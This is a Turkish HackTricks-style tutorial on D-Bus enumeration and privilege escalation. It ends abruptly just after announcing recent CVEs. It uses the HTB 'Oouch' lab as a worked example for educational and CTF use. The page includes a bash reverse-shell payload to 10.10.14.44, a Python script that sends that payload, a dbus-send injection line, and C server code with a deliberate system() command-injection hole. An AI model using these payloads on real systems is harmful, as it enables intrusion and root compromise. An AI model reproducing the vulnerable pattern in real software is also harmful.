# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>D-Bus Keşfi ve Komut Enjeksiyonuyla Yetki Yükseltme

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-numaralandırması"></span><span class="translation-source-anchor" id="gui-enumeration"></span>**GUI ile keşif**

D-Bus, Ubuntu masaüstü ortamlarında süreçler arası iletişimin (IPC) aracısı olarak kullanılır. Ubuntu'da birden fazla mesaj veri yolunun eşzamanlı çalıştığı görülür: Başlıca **ayrıcalıklı servislerin sistem genelinde ilgili servisleri kullanıma sunmak için kullandığı** sistem veri yolu ve oturum açmış her kullanıcı için yalnızca o kullanıcıyı ilgilendiren servisleri kullanıma sunan bir oturum veri yolu. Amacımız yetkileri yükseltmek olduğundan, burada öncelikle daha yüksek ayrıcalıklarla (örneğin root olarak) çalışan servislerle ilişkili sistem veri yoluna odaklanıyoruz. D-Bus mimarisinde her oturum veri yolu için bir 'yönlendirici' bulunur; bu yönlendirici, istemci mesajlarını, istemcilerin iletişim kurmak istedikleri servis için belirttiği adrese göre uygun servislere iletir.<sup>[[1]](#references)</sup>

D-Bus üzerindeki servisler, kullanıma sundukları **nesneler** ve **arayüzler** ile tanımlanır. Nesneler, standart nesne yönelimli programlama dillerindeki sınıf örneklerine benzetilebilir; her örnek, bir **nesne yolu** ile benzersiz biçimde tanımlanır. Dosya sistemi yoluna benzeyen bu yol, servisin kullanıma sunduğu her nesneyi benzersiz biçimde tanımlar. Araştırma açısından önemli bir arayüz, Introspect adlı tek bir yöntemi bulunan **org.freedesktop.DBus.Introspectable** arayüzüdür. Bu yöntem, nesnenin desteklediği yöntemlerin, sinyallerin ve özelliklerin XML gösterimini döndürür; burada özellikler ve sinyaller dışarıda bırakılarak yöntemlere odaklanılır.

D-Bus arayüzüyle iletişim kurmak için iki araç kullanıldı: D-Bus tarafından kullanıma sunulan yöntemlerin betiklerden kolayca çağrılmasını sağlayan **gdbus** adlı bir CLI aracı ve her veri yolundaki mevcut servisleri keşfetmek ve her servisin içerdiği nesneleri görüntülemek için tasarlanmış, Python tabanlı bir GUI aracı olan [**D-Feet**](https://wiki.gnome.org/Apps/DFeet).

```bash
sudo apt-get install d-feet
```

**Oturum veriyolunu** kontrol ediyorsanız önce geçerli adresi doğrulayın:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

İlk görselde, System Bus düğmesi seçildikten sonra **org.debin.apt** özellikle vurgulanmış olarak D-Bus sistem veri yoluna kayıtlı servisler gösteriliyor. D-Feet, nesneleri bulmak için bu servisi sorgular; ikinci görselde görüldüğü gibi seçilen nesnelerin arayüzlerini, metotlarını, özelliklerini ve sinyallerini görüntüler. Her metodun imzası da ayrıntılı olarak gösterilir.

Dikkat çekici bir özellik, servisin **işlem kimliğinin (pid)** ve **komut satırının** görüntülenmesidir. Bu bilgiler, servisin yükseltilmiş ayrıcalıklarla çalışıp çalışmadığını doğrulamak için yararlıdır ve araştırmanın konuyla ilgisi açısından önemlidir.

**D-Feet, metotların çağrılmasına da olanak tanır**: Kullanıcılar parametre olarak Python ifadeleri girebilir; D-Feet bunları servise iletmeden önce D-Bus türlerine dönüştürür.

Ancak **bazı metotların, çağrılabilmeleri için kimlik doğrulaması gerektirdiğini** unutmayın. Amacımız en başta kimlik bilgileri olmadan ayrıcalıklarımızı yükseltmek olduğundan bu metotları göz ardı edeceğiz.

Ayrıca bazı servislerin, bir kullanıcının belirli işlemleri yapmasına izin verilip verilmemesi gerektiğini org.freedeskto.PolicyKit1 adlı başka bir D-Bus servisine sorduğunu unutmayın.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Komut Satırından Listeleme**

### <span class="translation-source-anchor" id="list-service-objects"></span>Servis Nesnelerini Listeleme

Açık D-Bus arayüzlerini şu şekilde listelemek mümkündür:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

**`(activatable)`** olarak işaretlenmiş servisler özellikle ilgi çekicidir; çünkü **henüz çalışmıyorlardır**, ancak bir bus isteği onları gerektiğinde başlatabilir. `busctl list` ile yetinmeyin; bu adları çalıştıracakları gerçek ikili dosyalarla eşleştirin.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

Bu, etkinleştirilebilir bir ad için hangi `Exec=` yolunun başlayacağını ve hangi kimlikle çalışacağını hızlıca gösterir. İkili dosya veya onun çalıştırma zinciri yeterince korunmuyorsa etkin olmayan bir servis bile yetki yükseltme yolu hâline gelebilir.

Ayrıcalıklı bir USB imaj yazma servisi için, sistem veri yolundaki adını imaj yazma eylemine ilişkin **etkin** politikayla ilişkilendirin. Eski bir üretici kuralı, yönetici yetkilerine sahip bir Unix grubuna parola istemeden `ResultActive=yes` verebilir; mevcut hesabın bu gruba ait olduğunu, oturumun etkin olduğunu, kuralın gerçekten yüklendiğini ve başka bir kuralla geçersiz kılınmadığını, ayrıca kurulu yardımcı programın çağıranın seçtiği kaynak ve hedef yolları hâlâ kabul ettiğini doğrulayın. Servis tanımlayıcısı veya yalnızca eski bir paket sürümü, dosyalara keyfî erişimin mümkün olduğunu kanıtlamaz. Etkinleştirme tanımlayıcısının bulunmaması da hâlihazırda çalışan bir servisin varlığını dışlamaz. İmaj yazma metodunu çağırmadan sabit politika ve servis dosyalarını inceleyin; [orijinal servis analizine](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/) bakın.

#### <span class="translation-source-anchor" id="connections"></span>Bağlantılar

[Wikipedia'dan:](https://en.wikipedia.org/wiki/D-Bus) Bir süreç bir veri yoluna bağlantı kurduğunda, veri yolu bağlantıya _benzersiz bağlantı adı_ denilen özel bir veri yolu adı atar. Bu tür veri yolu adları değişmezdir—bağlantı var olduğu sürece değişmeyecekleri garanti edilir—ve daha da önemlisi, veri yolunun kullanım ömrü boyunca yeniden kullanılamazlar. Bu, aynı süreç veri yoluyla bağlantısını kapatıp yeni bir bağlantı oluştursa bile, o veri yoluna başka hiçbir bağlantıya aynı benzersiz bağlantı adının atanmayacağı anlamına gelir. Benzersiz bağlantı adları, başka durumlarda kullanılmasına izin verilmeyen iki nokta üst üste karakteriyle başladıkları için kolayca tanınır.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="hizmet-nesnesi-bilgileri"></span><span class="translation-source-anchor" id="service-object-info"></span>Servis Nesnesi Bilgileri

Ardından, arayüz hakkında şu komutla bazı bilgiler edinebilirsiniz:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Ayrıca bus adını ilgili `systemd` birimi ve yürütülebilir dosya yolu ile eşleştirin:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Bu, yetki yükseltme sırasında önemli olan operasyonel soruyu yanıtlar: **Bir metot çağrısı başarılı olursa eylemi hangi gerçek binary ve unit gerçekleştirecek?**

### <span class="translation-source-anchor" id="bir-service-objectin-arayüzlerini-listeleme"></span><span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Bir Servis Nesnesinin Arayüzlerini Listeleme

Yeterli izinlere sahip olmanız gerekir.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Bir Servis Nesnesinin Arayüzünü İnceleme

Bu örnekte `tree` parametresi kullanılarak keşfedilen en son arayüzün nasıl seçildiğine dikkat edin (_önceki bölüme bakın_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

`htb.oouch.Block` arayüzünün `.Block` metoduna (ilgilendiğimiz metoda) dikkat edin. Diğer sütunlardaki “s”, bir string beklendiği anlamına gelebilir.

Tehlikeli bir şey denemeden önce **okuma odaklı** veya başka bir düşük riskli metodu doğrulayın. Böylece üç durumu net biçimde ayırt edebilirsiniz: yanlış sözdizimi, erişilebilir ancak izin verilmiyor veya erişilebilir ve izin veriliyor.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="d-bus-yöntemlerini-politikalar-ve-eylemlerle-ilişkilendirme"></span><span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>D-Bus Metotlarını İlkeler ve Eylemlerle İlişkilendirin

Introspection, **neyi** çağırabileceğinizi söyler; ancak bir çağrıya **neden** izin verildiğini veya çağrının neden reddedildiğini söylemez. Gerçek bir yetki yükseltme ön incelemesi için genellikle **üç katmanı birlikte** incelemeniz gerekir:

1. **Etkinleştirme meta verileri** (`.service` dosyaları veya `SystemdService=`): Gerçekte hangi ikili dosyanın ve unit'in çalışacağını öğrenmek için.
2. **D-Bus XML ilkesi** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`): Kimlerin `own`, `send_destination` veya `receive_sender` kullanabileceğini öğrenmek için.
3. **Polkit eylem dosyaları** (`/usr/share/polkit-1/actions/*.policy`): Varsayılan yetkilendirme modelini (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`) öğrenmek için.

Yararlı komutlar:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

Bir D-Bus metodu ile bir Polkit eylemi arasında **bire bir eşleme olduğunu varsaymayın**. Aynı metot, değiştirilen nesneye veya çalışma zamanı bağlamına göre farklı bir eylem seçebilir. Bu nedenle pratik iş akışı şöyledir:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` ve ilgili `.policy` dosyalarında grep ile arama
3. `busctl call`, `gdbus call` veya `dbusmap --enable-probes --null-agent` ile düşük riskli canlı yoklamalar

Proxy veya uyumluluk servisleri ayrıca dikkat gerektirir. İstekleri önceden kurulmuş kendi bağlantısı üzerinden başka bir D-Bus servisine ileten **root olarak çalışan bir proxy**, özgün çağıranın kimliği yeniden doğrulanmadığı sürece arka uç servisin her isteği UID 0'dan gelmiş gibi değerlendirmesine istemeden yol açabilir.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="izlemeyakalama-arayüzü"></span><span class="translation-source-anchor" id="monitorcapture-interface"></span>Arayüzü İzleme/Yakalama

Yeterli ayrıcalıklarla (`send_destination` ve `receive_sender` ayrıcalıkları tek başına yeterli değildir) **bir D-Bus iletişimini izleyebilirsiniz**.

Bir **iletişimi** **izlemek** için **root olmanız gerekir.** Root olmanıza rağmen hâlâ sorun yaşıyorsanız [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) ve [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus) adreslerine bakın.

> [!WARNING]
> Bir D-Bus yapılandırma dosyasını, **root olmayan kullanıcıların iletişimi dinlemesine izin verecek** şekilde nasıl ayarlayacağınızı biliyorsanız lütfen **benimle iletişime geçin**!

İzlemenin farklı yolları:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

Aşağıdaki örnekte `htb.oouch.Block` arayüzü izlenir ve **mesaj "**_**lalalalal**_**" miscommunication aracılığıyla gönderilir**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Sonuçları Wireshark'ın açabileceği bir **pcapng** dosyasına kaydetmek için `monitor` yerine `capture` kullanabilirsiniz:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="tüm-gürültüyü-filtreleme"></span><span class="translation-source-anchor" id="filtering-all-the-noise"></span>Tüm gereksiz bilgileri filtreleme <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Bus üzerinde çok fazla bilgi varsa aşağıdaki gibi bir eşleşme kuralı belirtin:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Birden fazla kural belirtilebilir. Bir mesaj kurallardan _herhangi biriyle_ eşleşirse mesaj yazdırılır. Şöyle:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Eşleşme kuralı sözdizimi hakkında daha fazla bilgi için [D-Bus belgelerine](http://dbus.freedesktop.org/doc/dbus-specification.html) bakın.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="daha-fazla"></span><span class="translation-source-anchor" id="more"></span>Daha Fazlası

`busctl` çok daha fazla seçeneğe sahiptir; [**hepsini burada bulabilirsiniz**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="savunmasız-senaryo"></span><span class="translation-source-anchor" id="vulnerable-scenario"></span>**Güvenlik Açığı Bulunan Senaryo**

**HTB'deki "oouch" ana makinesinde bulunan qtc kullanıcısı olarak**, _/etc/dbus-1/system.d/htb.oouch.Block.conf_ konumunda **beklenmedik bir D-Bus yapılandırma dosyası** bulabilirsiniz:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Önceki yapılandırmadan, bu D-BUS iletişimi üzerinden **bilgi gönderip almak için `root` veya `www-data` kullanıcısı olmanız gerektiğini** unutmayın.

Docker konteyneri **aeb4525789d8** içinde **qtc** kullanıcısı olarak, _/code/oouch/routes.py._ dosyasında D-BUS ile ilgili bazı kodlar bulabilirsiniz. İlgili kod şudur:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Gördüğünüz gibi, **bir D-Bus arayüzüne bağlanıyor** ve **"Block" fonksiyonuna** "client_ip" değerini gönderiyor.

D-Bus bağlantısının diğer tarafında çalışan, C ile derlenmiş bir ikili dosya var. Bu kod, D-Bus bağlantısında **IP adresini dinliyor** ve verilen IP adresini engellemek için **`system` fonksiyonu aracılığıyla iptables'ı çağırıyor**.\
**`system` çağrısı, komut enjeksiyonuna karşı bilerek savunmasız bırakılmıştır**; dolayısıyla aşağıdaki gibi bir payload reverse shell oluşturacaktır: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-edin"></span><span class="translation-source-anchor" id="exploit-it"></span>Bunu istismar edin

Bu sayfanın sonunda **D-Bus uygulamasının eksiksiz C kodunu** bulabilirsiniz. Kodun 91-97. satırlarında **`D-Bus object path` değerinin** **ve `interface name` değerinin** nasıl **kaydedildiğini** görebilirsiniz. Bu bilgiler, D-Bus bağlantısına bilgi göndermek için gerekli olacaktır:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Ayrıca, 57. satırda bu D-Bus iletişimi için **kayıtlı olan tek metodun** `Block` olduğunu görebilirsiniz (_**Bu nedenle, aşağıdaki bölümde payload'lar `htb.oouch.Block` servis nesnesine, `/htb/oouch/Block` arayüzüne ve `Block` adlı metoda gönderilecek**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Aşağıdaki Python kodu, payload'u `block_iface.Block(runme)` aracılığıyla D-Bus bağlantısındaki `Block` metoduna gönderir (_önceki kod parçasından çıkarıldığını unutmayın_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl ve dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send`, “Message Bus”a mesaj göndermek için kullanılan bir araçtır.
- Message Bus, sistemlerin uygulamalar arasında kolayca iletişim kurmasını sağlayan bir yazılımdır. Message Queue ile ilişkilidir (mesajlar sırayla düzenlenir), ancak Message Bus’ta mesajlar abonelik modeliyle gönderilir ve iletim de çok hızlıdır.
- “-system” etiketi, mesajın bir oturum mesajı değil, sistem mesajı olduğunu belirtmek için kullanılır (varsayılan olarak).
- “–print-reply” etiketi, mesajımızı uygun biçimde yazdırmak ve yanıtları insan tarafından okunabilir bir biçimde almak için kullanılır.
- “–dest=Dbus-Interface-Block” Dbus arayüzünün adresidir.
- “–string:” – Arayüze göndermek istediğimiz mesajın türüdür. Mesaj göndermek için double, bytes, booleans, int ve objpath gibi çeşitli biçimler vardır. Bunlar arasında “object path”, Dbus arayüzüne bir dosyanın yolunu göndermek istediğimizde kullanışlıdır. Bu durumda, arayüze dosya adı altında bir komut iletmek için özel bir dosya (FIFO) kullanabiliriz. “string:;” – Bu, FIFO reverse shell dosyasını/komutunu yerleştirdiğimiz object path’i yeniden çağırmak içindir.

_`htb.oouch.Block.Block` içinde ilk bölümün (`htb.oouch.Block`) servis nesnesine, son bölümün (`.Block`) ise metot adına karşılık geldiğini unutmayın._

### <span class="translation-source-anchor" id="c-code"></span>C kodu

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="otomatik-enumeration-yardımcıları-2023-2025"></span><span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Otomatik Numaralandırma Yardımcıları (2023-2025)

Geniş bir D-Bus saldırı yüzeyini `busctl`/`gdbus` ile elle numaralandırmak kısa sürede zahmetli hâle gelir. Son birkaç yılda yayımlanan iki küçük FOSS aracı, red-team veya CTF çalışmalarında bu süreci hızlandırabilir:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap ("D-Bus için Nmap")
* Yazar: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* C ile yazılmıştır; her nesne yolunu dolaşan, `Introspect` XML'ini alan ve bunu sahibi olan PID/UID ile eşleyen tek bir statik ikili dosyadır (<50 kB).<sup>[[5]](#references)</sup>
* Yararlı seçenekler:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Araç, korumasız iyi bilinen adları `!` ile işaretleyerek *ele geçirebileceğiniz* (kontrolünü devralabileceğiniz) servisleri veya ayrıcalıksız bir kabuktan erişilebilen metot çağrılarını anında ortaya çıkarır.

### uptux.py
* Yazar: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* systemd birimlerindeki *yazılabilir* yolları **ve** aşırı izin veren D-Bus politika dosyalarını (ör. `send_destination="*"`) arayan, yalnızca Python kullanan bir betik.<sup>[[6]](#references)</sup>
* Hızlı kullanım:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* D-Bus modülü aşağıdaki dizinleri tarar ve normal bir kullanıcı tarafından taklit edilebilecek veya ele geçirilebilecek hizmetleri vurgular:
  * `/etc/dbus-1/system.d/` ve `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (üretici geçersiz kılmaları)

---

## <span class="translation-source-anchor" id="dikkat-çeken-d-bus-yetki-yükseltme-açıkları-2024-2025"></span><span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Dikkate Değer D-Bus Ayrıcalık Yükseltme Hataları (2024-2025)

Yakın zamanda yayımlanan CVE’leri takip etmek, özel kodlardaki benzer güvensiz kalıpları fark etmeye yardımcı olur. Yakın geçmişten iki iyi örnek şunlardır:<sup>[[2]](#references)[[3]](#references)</sup>

